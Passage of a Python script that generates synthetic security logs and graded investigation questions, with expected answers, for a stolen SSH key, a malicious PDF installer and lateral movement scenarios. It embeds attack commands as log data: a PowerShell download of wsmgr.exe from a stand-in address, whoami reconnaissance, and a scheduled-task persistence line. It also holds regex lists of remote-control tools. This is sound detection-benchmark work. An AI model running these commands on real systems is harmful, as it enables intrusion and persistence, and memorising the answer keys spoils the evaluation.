#!/usr/bin/env python3
"""Write the synthetic evaluation logs (public: no real log data in them) and the questions about them.

  python3 tools/make_eval_logs.py --out data/eval

stolen_key (2026-11-24, 13:00-17:00, three Linux servers and three Windows PCs): developer m.novak
  unpacks a "clipboard manager", clipshelf.exe, on LT-NOVAK. It copies her SSH key and talks to
  203.0.113.118. An hour later that address logs in to edge-gw1 as mnovak with the key, at the first
  try, and on its second visit goes on from there to db-pg1, where she never works herself.
bad_installer (2026-12-02, 08:00-12:00, three Windows PCs and a Linux file server): s.oduya downloads
  and runs PdfMergeSetup.exe on DESK-114. It writes pdfmerge.exe and a DLL in C:\\Users\\Public\\Libraries,
  and adds a scheduled task that starts the program every 30 minutes; each time it loads that DLL and
  calls 192.0.2.77. h.brandt on DESK-131 copies the setup file too, but never opens it.
lateral (2026-12-08, 12:00-16:00, four PCs, a Windows file server and a Linux wiki): the label-printing
  service on TW-RECV-01 is made to run commands and to fetch wsmgr.exe. With the service's account,
  svc_labels, the intruder starts wsmgr.exe on two more PCs and on the file server, is refused by the
  wiki server, and packs the contracts share into an archive that goes to 198.51.100.201.
quiet_day (2026-12-10, 07:00-11:30, three Windows and two Linux hosts): nothing bad. The daily
  off-site backup sends a lot to 203.0.113.90; c.wren's password for the storage server has expired,
  so WinSCP is refused until IT resets it; IT's agent installs ColorProof on her PC; an admin mistypes once.

Addresses are private or documentation ranges (RFC 5737); names are made up. Deterministic.
"""
from __future__ import annotations

import argparse
import sys
from dataclasses import dataclass
from datetime import datetime, timedelta
from pathlib import Path

from eval_log import EvalLog, Goal, Host, Part, Scenario, lines_where, problems, write

SYSTEM, NETSVC = r"NT AUTHORITY\SYSTEM", r"NT AUTHORITY\NETWORK SERVICE"
S32 = "C:\\Windows\\System32\\"
PF = "C:\\Program Files\\"
EXPLORER, SVCHOST, CMD = r"C:\Windows\explorer.exe", S32 + "svchost.exe", S32 + "cmd.exe"
POWERSHELL, SSH, WMI = S32 + r"WindowsPowerShell\v1.0\powershell.exe", S32 + r"OpenSSH\ssh.exe", S32 + r"wbem\WmiPrvSE.exe"
SCHTASKS, MSIEXEC = S32 + "schtasks.exe", S32 + "msiexec.exe"
SYS_DLLS = [S32 + d for d in ("winhttp.dll", "cryptsp.dll", "dwmapi.dll", "uxtheme.dll", "propsys.dll", "wldp.dll")]


class DayLog(EvalLog):
    """EvalLog, but no two processes of a host share an id, and Sysmon times get a random fraction."""

    def pid(self, key: tuple) -> int:
        taken = {n for k, n in self.pids.items() if k[0] == key[0]}
        while key not in self.pids:
            if (n := self.rng.randrange(1000, 20000) // 4 * 4) not in taken:
                self.pids[key] = n
        return self.pids[key]

    def _event(self, t: datetime, host: Host, code: str, fields: list[tuple[str, str]]) -> None:
        super()._event(t + timedelta(microseconds=self.rng.randrange(100_000)), host, code, fields)


@dataclass(frozen=True)
class Desk(Host):
    """A Windows host and the person who works on it."""
    user: str

    @property
    def home(self) -> str:
        return "C:\\Users\\" + self.user.split("\\")[1]


@dataclass(frozen=True)
class App:
    """A program in ordinary use. {home} and {n} (a number) are filled in; net holds "ip:port" or "web"."""
    path: str
    dlls: tuple[str, ...] = ()    # its own, in its folder; "!" marks an unsigned one
    args: tuple[str, ...] = ("",)
    net: tuple[str, ...] = ()
    writes: tuple[str, ...] = ()
    child: str = ""               # arguments of the child processes it starts of itself
    starts: int = 1
    busy: int = 8                 # events per start, besides the start and its DLLs


@dataclass(frozen=True)
class Site:
    dns: str
    files: str
    web: tuple[str, ...]
    updater: str
    updater_args: str = "/ua /installsource scheduler"


def stem(path: str) -> str:
    return path.rsplit("\\", 1)[1].rsplit(".", 1)[0].lower()


def secs(s: float) -> timedelta:
    return timedelta(seconds=s)


def use(log: DayLog, d: Desk, site: Site, app: App, t0: datetime, t1: datetime, k: int) -> None:
    """One run of a program: its start, the DLLs it loads, then connections and files until t1."""
    rng, key = log.rng, (d.name, stem(app.path), k)
    fill = lambda s: s.replace("{home}", d.home).replace("{n}", str(rng.randrange(10, 99)))  # noqa: E731
    log.process(t0, d, d.user, app.path, f'"{app.path}" {fill(rng.choice(app.args))}'.rstrip(), EXPLORER, key,
                (d.name, "explorer"))
    own = [app.path.rsplit("\\", 1)[0] + "\\" + x.lstrip("!") for x in app.dlls]
    for j, dll in enumerate(own + rng.sample(SYS_DLLS, 1)):
        log.dll(t0 + secs(0.2 + 0.3 * j + rng.random() / 5), d, d.user, app.path, dll, key,
                signed=not any(x[0] == "!" and dll.endswith(x[1:]) for x in app.dlls))
    for j in range(app.busy):
        t = t0 + secs(4) + (t1 - t0 - secs(10)) * ((j + rng.random()) / app.busy)
        if app.child and rng.random() < 0.15:
            log.process(t, d, d.user, app.path, f'"{app.path}" {app.child}', app.path, key + (j,), key)
        elif app.writes and (not app.net or rng.random() < 0.25):
            log.file(t, d, d.user, app.path, fill(rng.choice(app.writes)), key)
        else:
            dst = rng.choice(app.net)
            ip, port = (rng.choice(site.web), "443") if dst == "web" else dst.split(":")
            log.connect(t, d, d.user, app.path, ip, port, key)


def background(log: DayLog, d: Host, site: Site, t0: datetime, t1: datetime) -> None:
    """What Windows does by itself: name lookups, file shares, the updater, maintenance jobs."""
    rng, h = log.rng, d.name
    log.pids[(h, "system")] = 4
    t = t0 + secs(rng.uniform(20, 300))
    while t < t1 - secs(60):
        log.connect(t, d, NETSVC, SVCHOST, site.dns, 53, (h, "dns"))
        if d.ip != site.files and rng.random() < 0.4:
            log.connect(t + secs(2 + rng.random()), d, SYSTEM, "System", site.files, 445, (h, "system"))
        t += secs(rng.uniform(240, 800))
    jobs = [(S32 + "taskhostw.exe", "taskhostw.exe", S32 + "taskschd.dll", ""),
            (S32 + "sppsvc.exe", S32 + "sppsvc.exe", S32 + "sppobjs.dll", ""),
            (S32 + "cleanmgr.exe", "cleanmgr.exe /autoclean /d C:", S32 + "vssapi.dll", ""),
            (S32 + "defrag.exe", "defrag.exe -c -h -k -g", S32 + "sxshared.dll", ""),
            (S32 + "wsqmcons.exe", "wsqmcons.exe", S32 + "wer.dll", ""),
            (S32 + "SearchProtocolHost.exe", "SearchProtocolHost.exe Global\\UsGthrFltPipeMssGthrPipe",
             S32 + "mssprxy.dll", ""),
            (WMI, f"{WMI} -secured -Embedding", S32 + r"wbem\cimwin32.dll", "")]
    jobs = rng.sample(jobs, 4) + [(site.updater, f'"{site.updater}" {site.updater_args}', S32 + "winhttp.dll", "web")]
    rng.shuffle(jobs)
    for j, (image, cmd, dll, net) in enumerate(jobs):
        t = t0 + secs(120) + (t1 - t0 - secs(400)) * ((j + rng.random()) / len(jobs))
        log.process(t, d, SYSTEM, image, cmd, SVCHOST, (h, "job", j), (h, "schedule"))
        log.dll(t + secs(0.4), d, SYSTEM, image, dll, (h, "job", j))
        if net:
            log.connect(t + secs(2.1), d, SYSTEM, image, rng.choice(site.web), 443, (h, "job", j))
            log.file(t + secs(9.5), d, SYSTEM, image, rf"C:\Windows\Temp\upd{rng.randrange(1000, 9999)}.tmp", (h, "job", j))


def desktop(log: DayLog, d: Desk, site: Site, apps: tuple[App, ...], t0: datetime, t1: datetime) -> None:
    """A working day at one PC: its programs, each started some times, over the Windows background."""
    background(log, d, site, t0, t1)
    for app in apps:
        span = (t1 - t0) / app.starts
        for k in range(app.starts):
            begin = t0 + span * k + (secs(log.rng.uniform(20, 600)) if app.starts == 1 else span * log.rng.random() * 0.4)
            use(log, d, site, app, begin, t0 + span * (k + 1), k)


def session(log: DayLog, srv: Host, account: str, ip: str, t: datetime, minutes: float, how: str = "publickey",
            port: int = 0) -> None:
    port = port or log.port()
    log.sshd(t, srv, f"Accepted {how} for {account} from {ip} port {port} ssh2")
    log.sshd(t, srv, f"pam_unix(sshd:session): session opened for user {account}(uid={1000 + sum(map(ord, account)) % 60}) "
                     "by (uid=0)")
    end = t + timedelta(minutes=minutes)
    log.sshd(end, srv, f"Received disconnect from {ip} port {port}:11: disconnected by user")
    log.sshd(end, srv, f"pam_unix(sshd:session): session closed for user {account}")


def source_port(log: DayLog) -> int:
    """Of the connection just written, so that sshd can log the same one."""
    return int(dict(log.items[-1][3])["SourcePort"])


def ssh_dial(log: DayLog, d: Desk, srv: Host, account: str, t: datetime) -> int:
    """Someone types ssh in a PowerShell window; returns the client port."""
    key = (d.name, "ssh", t)
    log.process(t, d, d.user, SSH, f"ssh {account}@{srv.name}", POWERSHELL, key, (d.name, "shell"))
    log.dll(t + secs(0.1), d, d.user, SSH, S32 + "libcrypto.dll", key)
    log.connect(t + secs(0.4), d, d.user, SSH, srv.ip, 22, key)
    return source_port(log)


def ssh_from(log: DayLog, d: Desk, srv: Host, account: str, t: datetime, minutes: float) -> None:
    port = ssh_dial(log, d, srv, account, t)
    session(log, srv, account, d.ip, t + secs(1.6), minutes, port=port)


def every(log: DayLog, t0: datetime, t1: datetime, minutes: int):
    t = t0 + secs(log.rng.uniform(60, 400))
    while t < t1 - secs(240):
        yield t
        t += secs(minutes * 60 + log.rng.uniform(0, 9))


def job_logins(log: DayLog, srv: Host, account: str, ip: str, t0: datetime, t1: datetime, minutes: int) -> None:
    """A service account that logs in with its key on a timer."""
    for t in every(log, t0, t1, minutes):
        session(log, srv, account, ip, t, 0.2 + log.rng.random())


def part(rows: list[dict], marks: list[str], *needles: str) -> Part:
    return Part(lines_where(rows, lambda r: all(n in r for n in needles)), marks)


def span_of(t0: datetime, t1: datetime) -> tuple[str, str]:
    return f"{t0:%Y-%m-%d %H:%M}", f"{t1:%Y-%m-%d %H:%M}"


def stolen_key(seed: int = 4101) -> Scenario:
    log = DayLog(seed, datetime(2026, 11, 24))
    at = log.at
    t0, t1 = at(13, 0), at(17, 0)
    gw, web, db = Host("edge-gw1", "172.20.0.10"), Host("app-web3", "172.20.8.21"), Host("db-pg1", "172.20.8.40")
    novak = Desk("LT-NOVAK", "172.20.30.15", r"HARBOR\m.novak")
    ruiz = Desk("PC-OPS-4", "172.20.30.22", r"HARBOR\t.ruiz")
    falkner = Desk("PC-QA-2", "172.20.30.37", r"HARBOR\e.falkner")
    thief, hale = "203.0.113.118", "198.51.100.77"
    site = Site("172.20.0.2", "172.20.0.30",
                ("198.51.100.12", "198.51.100.34", "203.0.113.15", "203.0.113.16", "192.0.2.41"),
                PF + r"Google\Update\GoogleUpdate.exe")
    chrome = App(PF + r"Google\Chrome\Application\chrome.exe", ("chrome_elf.dll", "chrome.dll"), net=("web",),
                 writes=(r"{home}\Downloads\release-notes-{n}.pdf", r"{home}\Downloads\screenshot-{n}.png"),
                 child="--type=renderer --lang=en-US", busy=34)
    outlook = App(PF + r"Microsoft Office\root\Office16\OUTLOOK.EXE", ("mso.dll",), net=("172.20.0.25:443",),
                  writes=(r"{home}\Documents\minutes-{n}.docx",), busy=14)
    code = App(PF + r"Microsoft VS Code\Code.exe", ("ffmpeg.dll",), (r"{home}\src\billing", r"{home}\src\portal"),
               ("172.20.8.15:443", "web"),
               (r"{home}\src\billing\migrations\{n}_invoice.sql", r"{home}\src\portal\view{n}.ts"),
               busy=14)
    excel = App(PF + r"Microsoft Office\root\Office16\EXCEL.EXE", ("mso.dll",), (r'"{home}\Documents\oncall-{n}.xlsx"',),
                writes=(r"{home}\Documents\capacity-{n}.xlsx",), starts=2, busy=2)
    qa = App(PF + r"Harbor\TestDeck\testdeck.exe", ("!deckcore.dll",), ("--suite smoke", "--suite checkout"),
             ("172.20.8.21:443",), (r"{home}\TestDeck\run-{n}.html",), starts=4, busy=5)
    desktop(log, novak, site, (chrome, outlook, code), t0, t1)
    desktop(log, ruiz, site, (chrome, outlook, excel), t0, t1)
    desktop(log, falkner, site, (chrome, outlook, qa), t0, t1)

    # work on the servers: everybody enters through edge-gw1
    for d, account, srv, t, mins in (
            (novak, "mnovak", web, at(13, 20, 11.3), 27), (novak, "mnovak", web, at(16, 8, 41.7), 25),
            (ruiz, "truiz", db, at(13, 52, 5.2), 19), (ruiz, "truiz", web, at(14, 49, 30.4), 12),
            (ruiz, "truiz", db, at(16, 35, 12.9), 14), (falkner, "efalkner", web, at(14, 12, 50.1), 16),
            (falkner, "efalkner", web, at(15, 57, 3.8), 9)):
        ssh_from(log, d, gw, account, t, mins)
        session(log, srv, account, gw.ip, t + secs(48), mins - 2)
    for t, mins in ((at(13, 6, 20), 31), (at(14, 24, 2), 22), (at(15, 33, 47), 40)):  # ihale works from home
        session(log, gw, "ihale", hale, t, mins)
        session(log, web, "ihale", gw.ip, t + secs(65), mins - 3)
    job_logins(log, db, "pgsync", web.ip, t0, t1, 20)
    job_logins(log, web, "ci-deploy", "172.20.8.15", t0, t1, 45)
    for srv in (gw, web, db):
        for t in every(log, t0, t1, 30):  # the monitor only looks whether sshd answers
            log.sshd(t, srv, f"Connection closed by 172.20.0.5 port {log.port()} [preauth]")

    # the theft on LT-NOVAK
    clip, key = novak.home + r"\Tools\ClipShelf\clipshelf.exe", (novak.name, "clipshelf")
    log.file(at(13, 29, 44.1), novak, novak.user, chrome.path, novak.home + r"\Downloads\ClipShelf-portable.zip",
             (novak.name, "chrome", 0))
    log.file(at(13, 31, 2.6), novak, novak.user, EXPLORER, clip, (novak.name, "explorer"))
    log.process(at(13, 31, 20.2), novak, novak.user, clip, f'"{clip}"', EXPLORER, key, (novak.name, "explorer"))
    log.dll(at(13, 31, 20.7), novak, novak.user, clip, S32 + "winhttp.dll", key)
    log.file(at(13, 33, 8.4), novak, novak.user, clip, novak.home + r"\Tools\ClipShelf\store\id_ed25519", key)
    for m in (33, 48, 63, 95, 141):
        log.connect(at(13, m, 11 + log.rng.random() * 30), novak, novak.user, clip, thief, 8443, key)
    # the key in other hands
    session(log, gw, "mnovak", thief, at(14, 37, 12), 1.8)
    session(log, gw, "mnovak", thief, at(14, 58, 40), 53.5)
    session(log, db, "mnovak", gw.ip, at(15, 3, 26), 45.2)

    rows = log.rows()
    parts = {
        "foreign_login": part(rows, [thief], "Accepted publickey for mnovak", f"from {thief} "),
        "foreign_account": part(rows, ["mnovak"], "Accepted publickey", f"from {thief} "),
        "home_login": part(rows, [novak.ip, novak.name], "Accepted publickey for mnovak", f"from {novak.ip} "),
        "hop": part(rows, [db.name], f" {db.name} sshd", "Accepted publickey for mnovak"),
        "key_copy": part(rows, ["id_ed25519"], "EventID=11 ", "id_ed25519"),
        "clip_net": part(rows, [thief], "EventID=3 ", "clipshelf.exe"),
    }
    goals = [
        Goal("key-address", "value", f"{thief} is not one of our offices. Did it get in anywhere, and as whom?",
             "Yes: it logged in to edge-gw1 twice as mnovak, at 14:37:12 and 14:58:40, with a key and without any "
             "failed try.",
             ["foreign_account"], value=thief),
        Goal("key-program", "value",
             "Is clipshelf.exe just a harmless clipboard tool, or did it touch something it shouldn't have?",
             "Not harmless: on LT-NOVAK, as m.novak, it wrote a copy of an SSH private key (id_ed25519) into its own "
             f"folder at 13:33 and connected to {thief}:8443 five times from 13:33 on.",
             ["key_copy", "clip_net"], value="clipshelf.exe"),
        Goal("key-two-places", "open",
             "Has any account been coming in to the SSH gateway from two different places this afternoon?",
             f"Yes, mnovak: from her own laptop {novak.ip} (13:20, 16:08) and from the outside address {thief} (14:37, "
             "14:58). Every other account on edge-gw1 has one source address.", ["foreign_login", "home_login"]),
        Goal("key-next", "open", "Once the outsider was on the gateway, where did they go next?",
             "To db-pg1: mnovak logged in there with a key from edge-gw1 (172.20.0.10) at 15:03:26, during the "
             "outsider's second session, and left at 15:48. mnovak is on db-pg1 at no other time.", ["hop"]),
        Goal("key-leak", "cross",
             "How could a stranger have had a working key for our gateway? Trace it back to a PC if you can.",
             f"From LT-NOVAK: clipshelf.exe copied m.novak's key id_ed25519 at 13:33 and connected to {thief}, the "
             "address that logged in to edge-gw1 as mnovak at 14:37.", ["key_copy", "clip_net", "foreign_login"]),
        Goal("key-old-account", "none",
             "We closed jfisk's account when he left in October. Please confirm nobody has used it.",
             "Nobody has: jfisk appears nowhere, neither on the Linux servers nor on the PCs.", value="jfisk",
             absent=["fisk"], about=["jfisk"]),
    ]
    story = ("A fake clipboard manager, clipshelf.exe, copies m.novak's SSH key on LT-NOVAK and talks to 203.0.113.118. "
             "That address then logs in to edge-gw1 as mnovak with the key, without a failed try, and goes on to db-pg1.")
    return Scenario("stolen_key", story, span_of(t0, t1), rows, parts, goals)


def bad_installer(seed: int = 4202) -> Scenario:
    log = DayLog(seed, datetime(2026, 12, 2))
    at = log.at
    t0, t1 = at(8, 0), at(12, 0)
    files = Host("files-lx", "10.44.9.6")
    oduya = Desk("DESK-114", "10.44.2.114", r"LINDEN\s.oduya")
    brandt = Desk("DESK-131", "10.44.2.131", r"LINDEN\h.brandt")
    imai = Desk("DESK-127", "10.44.2.127", r"LINDEN\k.imai")
    caller = "192.0.2.77"
    site = Site("10.44.0.2", files.ip, ("203.0.113.64", "203.0.113.71", "198.51.100.88", "198.51.100.93", "192.0.2.12"),
                r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe")
    edge = App(r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", ("msedge_elf.dll", "msedge.dll"),
               net=("web",), writes=(r"{home}\Downloads\quote-{n}.pdf", r"{home}\Downloads\floorplan-{n}.jpg"),
               child="--type=utility --lang=en-GB", busy=38)
    mail = App(PF + r"Mozilla Thunderbird\thunderbird.exe", ("xul.dll", "nss3.dll"), net=("10.44.0.8:993", "10.44.0.8:587"),
               writes=(r"{home}\Documents\Attachments\offer-{n}.pdf",), busy=16)
    writer = App(PF + r"LibreOffice\program\swriter.exe", ("sal3.dll",), (r'"{home}\Documents\tender-{n}.odt"',),
                 writes=(r"{home}\Documents\tender-{n}.odt", r"{home}\Documents\letter-{n}.odt"), starts=3, busy=3)
    cad = App(PF + r"Linden\PlanDraw\plandraw.exe", ("!pdgeom.dll", "pdprint.dll"), (r'"{home}\Plans\unit-{n}.pdr"',),
              ("10.44.9.6:445",), (r"{home}\Plans\unit-{n}.pdr",), starts=3, busy=7)
    desktop(log, oduya, site, (edge, mail, writer), t0, t1)
    desktop(log, brandt, site, (edge, mail, cad), t0, t1)
    desktop(log, imai, site, (edge, mail), t0, t1)

    # k.imai looks after the file server and installs fonts on her own PC; two services log in on timers
    for t, mins in ((at(8, 24, 10.2), 18), (at(9, 41, 33.9), 35), (at(11, 12, 8.6), 21)):
        ssh_from(log, imai, files, "kimai", t, mins)
    job_logins(log, files, "plansync", "10.44.9.14", t0, t1, 15)
    job_logins(log, files, "nas-mirror", "10.44.9.20", t0, t1, 40)
    for t in every(log, t0, t1, 20):
        log.sshd(t, files, f"Connection closed by 10.44.0.5 port {log.port()} [preauth]")
    fonts, key = imai.home + r"\Downloads\LindenFonts-Setup.exe", (imai.name, "fonts")
    log.file(at(10, 9, 51.3), imai, imai.user, edge.path, fonts, (imai.name, "msedge", 0))
    log.process(at(10, 11, 2.8), imai, imai.user, fonts, f'"{fonts}"', EXPLORER, key, (imai.name, "explorer"))
    log.dll(at(10, 11, 3.1), imai, imai.user, fonts, S32 + "uxtheme.dll", key)
    for j, name in enumerate(("LindenSans-Regular.ttf", "LindenSans-Bold.ttf", "readme.txt")):
        log.file(at(10, 11, 6.2 + j), imai, imai.user, fonts, PF + "Linden\\Fonts\\" + name, key)
    for t, args in ((at(8, 51, 14.7), "/query /fo LIST"), (at(11, 2, 40.1), '/query /tn "Linden Disk Report" /v')):
        key = (imai.name, "schtasks", t)
        log.process(t, imai, imai.user, SCHTASKS, f"schtasks.exe {args}", POWERSHELL, key, (imai.name, "shell"))
        log.dll(t + secs(0.2), imai, imai.user, SCHTASKS, S32 + "taskschd.dll", key)

    # DESK-114: the download, the installer, the task
    h, user, shell = oduya.name, oduya.user, (oduya.name, "explorer")
    setup, tool = oduya.home + r"\Downloads\PdfMergeSetup.exe", oduya.home + r"\AppData\Local\PdfMerge\pdfmerge.exe"
    dll = r"C:\Users\Public\Libraries\mergecore.dll"
    log.connect(at(9, 21, 33.4), oduya, user, edge.path, "203.0.113.64", 443, (h, "msedge", 0))
    log.file(at(9, 21, 40.9), oduya, user, edge.path, setup, (h, "msedge", 0))
    log.process(at(9, 23, 18.2), oduya, user, setup, f'"{setup}"', EXPLORER, (h, "setup"), shell)
    log.dll(at(9, 23, 18.6), oduya, user, setup, S32 + "uxtheme.dll", (h, "setup"))
    log.file(at(9, 23, 25.1), oduya, user, setup, tool, (h, "setup"))
    log.file(at(9, 23, 25.8), oduya, user, setup, dll, (h, "setup"))
    task = f'schtasks.exe /create /tn "PdfMerge Update Check" /tr "{tool} /background" /sc minute /mo 30 /f'
    log.process(at(9, 23, 31.7), oduya, user, SCHTASKS, task, setup, (h, "task"), (h, "setup"))
    for k in range(6):  # once from the installer, then from the task
        first, key = k == 0, (h, "pdfmerge", k)
        t = at(9, 23 + 30 * k, 40.3 if first else 32 + log.rng.random())
        log.process(t, oduya, user, tool, f'"{tool}"' + ("" if first else " /background"), setup if first else SVCHOST, key,
                    (h, "setup") if first else (h, "schedule"))
        log.dll(t + secs(0.3), oduya, user, tool, S32 + "winhttp.dll", key)
        log.dll(t + secs(0.5), oduya, user, tool, dll, key, signed=False)
        for s in (4 + log.rng.random(), 9 + log.rng.random() * 10):
            log.connect(t + secs(s), oduya, user, tool, caller, 443, key)
    # DESK-131: h.brandt takes the setup file from the share and leaves it unopened
    log.connect(at(10, 41, 3.5), brandt, brandt.user, EXPLORER, files.ip, 445, (brandt.name, "explorer"))
    log.file(at(10, 41, 5.2), brandt, brandt.user, EXPLORER, brandt.home + r"\Desktop\PdfMergeSetup.exe",
             (brandt.name, "explorer"))

    rows = log.rows()
    parts = {
        "installer_run": part(rows, [h, "s.oduya"], "Image=" + setup),
        "dropped_exe": part(rows, ["pdfmerge.exe"], "EventID=11 ", "TargetFilename=" + tool),
        "dropped_dll": part(rows, ["mergecore.dll"], "EventID=11 ", "TargetFilename=" + dll),
        "task": part(rows, ["PdfMerge Update Check", "schtasks"], "EventID=1 ", "schtasks.exe /create"),
        "odd_dll": part(rows, ["mergecore.dll", r"Users\Public\Libraries"], "EventID=7 ", "ImageLoaded=" + dll),
        "calls": part(rows, ["pdfmerge.exe"], "EventID=3 ", f"DestinationIp={caller} "),
        "copy": part(rows, [brandt.name, "h.brandt"], "EventID=11 ", r"h.brandt\Desktop\PdfMergeSetup.exe"),
    }
    goals = [
        Goal("inst-files", "value", "Which programs or libraries did PdfMergeSetup.exe put on disk, and who ran it?",
             "s.oduya ran it on DESK-114 at 09:23:18. It wrote pdfmerge.exe (in her AppData\\Local\\PdfMerge) and "
             "mergecore.dll (in C:\\Users\\Public\\Libraries).", ["installer_run", "dropped_exe", "dropped_dll"],
             value="PdfMergeSetup.exe"),
        Goal("inst-address", "value", f"The firewall team asks about traffic to {caller}. What on our side is calling it?",
             "Only pdfmerge.exe on DESK-114 (user s.oduya), on port 443, twice after each start: at 09:23 and then "
             "every 30 minutes until 11:53.", ["calls"], value=caller),
        Goal("inst-autostart", "open",
             "Did anybody or anything set up a new job this morning that keeps starting by itself?",
             "Yes: on DESK-114 at 09:23:31 PdfMergeSetup.exe created the scheduled task \"PdfMerge Update Check\" with "
             "schtasks.exe; it starts pdfmerge.exe every 30 minutes.", ["task"]),
        Goal("inst-library", "open",
             "I'm looking for programs that load code from a folder where no library should be. Any today?",
             "Yes: pdfmerge.exe on DESK-114 loads the unsigned mergecore.dll from C:\\Users\\Public\\Libraries, six "
             "times from 09:23. All other libraries come from the Windows or Program Files folders.", ["odd_dll"]),
        Goal("inst-spread", "cross",
             "How far did that bogus PDF tool's setup file get: which PCs have it, and where was it opened?",
             "Two PCs: DESK-114 (s.oduya, downloaded 09:21), where it was opened at 09:23, and DESK-131 (h.brandt, "
             "copied to the desktop at 10:41), where it was never opened.", ["copy", "installer_run"]),
        Goal("inst-remote-control", "none",
             "Any sign that somebody took over a screen from afar, over RDP or with one of those support tools?",
             "No: there are no remote desktop connections and no remote-control program ran on any PC.",
             absent=[r"DestinationPort=(3389|59\d\d|5938|6568|7070|21115|21116)\b",
                     r"mstsc|rdpclip|termsrv|anydesk|teamviewer|rustdesk|vnc|screenconnect|connectwise|splashtop|"
                     r"quickassist|logmein|gotoassist|ammyy|supremo|atera|dameware|radmin|"
                     r"msra\.exe|remoting_host|bomgar|netsupport"],
             about=["rdp", "remote desktop", "remote-desktop", "remote control", "remote-control", "screen", "support tool",
                    "anydesk", "teamviewer", "vnc", "rustdesk", "quickassist", "logmein", "screenconnect", "mstsc", "3389",
                    "5900", "5938"]),
    ]
    story = ("s.oduya downloads and runs PdfMergeSetup.exe on DESK-114. It writes pdfmerge.exe and an unsigned DLL in "
             "C:\\Users\\Public\\Libraries, and adds a scheduled task; every 30 minutes the program loads the DLL and "
             "calls 192.0.2.77. h.brandt on DESK-131 copies the setup file but never opens it.")
    return Scenario("bad_installer", story, span_of(t0, t1), rows, parts, goals)


def lateral(seed: int = 4303) -> Scenario:
    log = DayLog(seed, datetime(2026, 12, 8))
    at = log.at
    t0, t1 = at(12, 0), at(16, 0)
    srv, wiki = Host("TW-SRV-FS", "192.168.40.5"), Host("tw-wiki", "192.168.40.9")
    recv = Desk("TW-RECV-01", "192.168.40.21", r"TIDEWAY\p.lindqvist")
    acct = Desk("TW-ACCT-03", "192.168.40.33", r"TIDEWAY\r.mbeki")
    plan = Desk("TW-PLAN-05", "192.168.40.45", r"TIDEWAY\j.sorel")
    falk = Desk("TW-ADM-02", "192.168.40.12", r"TIDEWAY\l.falk")
    drop, labels = "198.51.100.201", r"TIDEWAY\svc_labels"
    site = Site("192.168.40.2", srv.ip, ("203.0.113.130", "203.0.113.137", "198.51.100.170", "192.0.2.201", "192.0.2.208"),
                PF + r"Mozilla Firefox\updater.exe", "--check --silent")
    firefox = App(PF + r"Mozilla Firefox\firefox.exe", ("mozglue.dll", "lgpllibs.dll"),
                  net=("web", "web", "192.168.40.9:443"),
                  writes=(r"{home}\Downloads\waybill-{n}.pdf", r"{home}\Downloads\tariff-{n}.csv"),
                  child="-contentproc --channel=4 tab", busy=26)
    outlook = App(PF + r"Microsoft Office\Office16\OUTLOOK.EXE", ("olmapi32.dll",), net=("192.168.40.7:443",),
                  writes=(r"{home}\Documents\From mail\manifest-{n}.xlsx",), busy=12)
    excel = App(PF + r"Microsoft Office\Office16\EXCEL.EXE", ("oart.dll",), (r'"{home}\Documents\ledger-{n}.xlsx"',),
                writes=(r"{home}\Documents\ledger-{n}.xlsx",), starts=3, busy=2)
    dock = App(PF + r"Tideway\DockView\dockview.exe", ("!dockmap.dll",), ("--gate 2",), ("192.168.40.8:1433",),
               (r"C:\ProgramData\DockView\arrivals-{n}.csv",), busy=16)
    route = App(PF + r"RouteBoard\routeboard.exe", ("rbmap.dll", "rbcore.dll"), (r'"{home}\Routes\week-{n}.rbd"',),
                ("192.168.40.8:1433",), (r"{home}\Routes\week-{n}.rbd",), starts=2, busy=6)
    desktop(log, recv, site, (firefox, dock), t0, t1)
    desktop(log, acct, site, (firefox, outlook, excel), t0, t1)
    desktop(log, plan, site, (firefox, outlook, route), t0, t1)
    desktop(log, falk, site, (firefox, outlook), t0, t1)
    background(log, srv, site, t0, t1)
    for t in every(log, t0, t1, 12):  # what people save on the shares
        path = log.rng.choice((r"Planning\week", r"Accounts\invoice", r"Contracts\carrier", r"Receiving\damage"))
        log.file(t, srv, SYSTEM, "System", rf"D:\Shares\{path}-{log.rng.randrange(100, 999)}.docx", (srv.name, "system"))
    zip7 = PF + r"7-Zip\7z.exe"
    log.process(at(12, 47, 19.3), plan, plan.user, zip7, rf'"{zip7}" x "{plan.home}\Downloads\carrier-rates.zip"', EXPLORER,
                (plan.name, "7z"), (plan.name, "explorer"))
    log.file(at(12, 47, 20.1), plan, plan.user, zip7, plan.home + r"\Downloads\carrier-rates.csv", (plan.name, "7z"))
    for t, mins in ((at(12, 18, 44.2), 22), (at(13, 35, 6.6), 17), (at(15, 24, 51.0), 26)):
        ssh_from(log, falk, wiki, "lfalk", t, mins)
    mstsc = S32 + "mstsc.exe"
    for t in (at(12, 52, 33.4), at(14, 31, 27.2)):
        key = (falk.name, "mstsc", t)
        log.process(t, falk, falk.user, mstsc, f'"{mstsc}" /v:{srv.name}', EXPLORER, key, (falk.name, "explorer"))
        log.connect(t + secs(2.6), falk, falk.user, mstsc, srv.ip, 3389, key)
    job_logins(log, wiki, "wikibackup", "192.168.40.8", t0, t1, 25)
    # the label service renders and prints labels all day
    printer, render = PF + r"LabelPrint\labelprint.exe", PF + r"LabelPrint\render.exe"
    service = (recv.name, "labelprint")
    for k, t in enumerate(every(log, t0, t1, 13)):
        key = (recv.name, "render", k)
        log.process(t, recv, labels, render, f'"{render}" --batch {log.rng.randrange(4000, 4999)}', printer, key, service)
        log.file(t + secs(1.2), recv, labels, render, rf"C:\ProgramData\LabelPrint\spool\{k:03}.prn", key)
        log.connect(t + secs(2.5), recv, labels, printer, "192.168.40.60", 9100, service)

    # TW-RECV-01: commands through the label service, then the tool
    first, there = r"C:\ProgramData\LabelPrint\wsmgr.exe", r"C:\Windows\Temp\wsmgr.exe"
    h, tool = recv.name, (recv.name, "wsmgr")
    fetch = f"powershell.exe Invoke-WebRequest http://{drop}/wsmgr.exe -OutFile {first}"
    log.process(at(13, 2, 8.4), recv, labels, CMD, "cmd.exe /c whoami & hostname & ipconfig", printer, (h, "cmd"), service)
    log.process(at(13, 3, 40.7), recv, labels, POWERSHELL, fetch, printer, (h, "fetch"), service)
    log.connect(at(13, 3, 42.2), recv, labels, POWERSHELL, drop, 80, (h, "fetch"))
    log.file(at(13, 3, 43.0), recv, labels, POWERSHELL, first, (h, "fetch"))
    log.process(at(13, 4, 31.5), recv, labels, first, first, printer, tool, service)
    log.dll(at(13, 4, 31.9), recv, labels, first, S32 + "winhttp.dll", tool)
    for m in range(4, 170, 18):
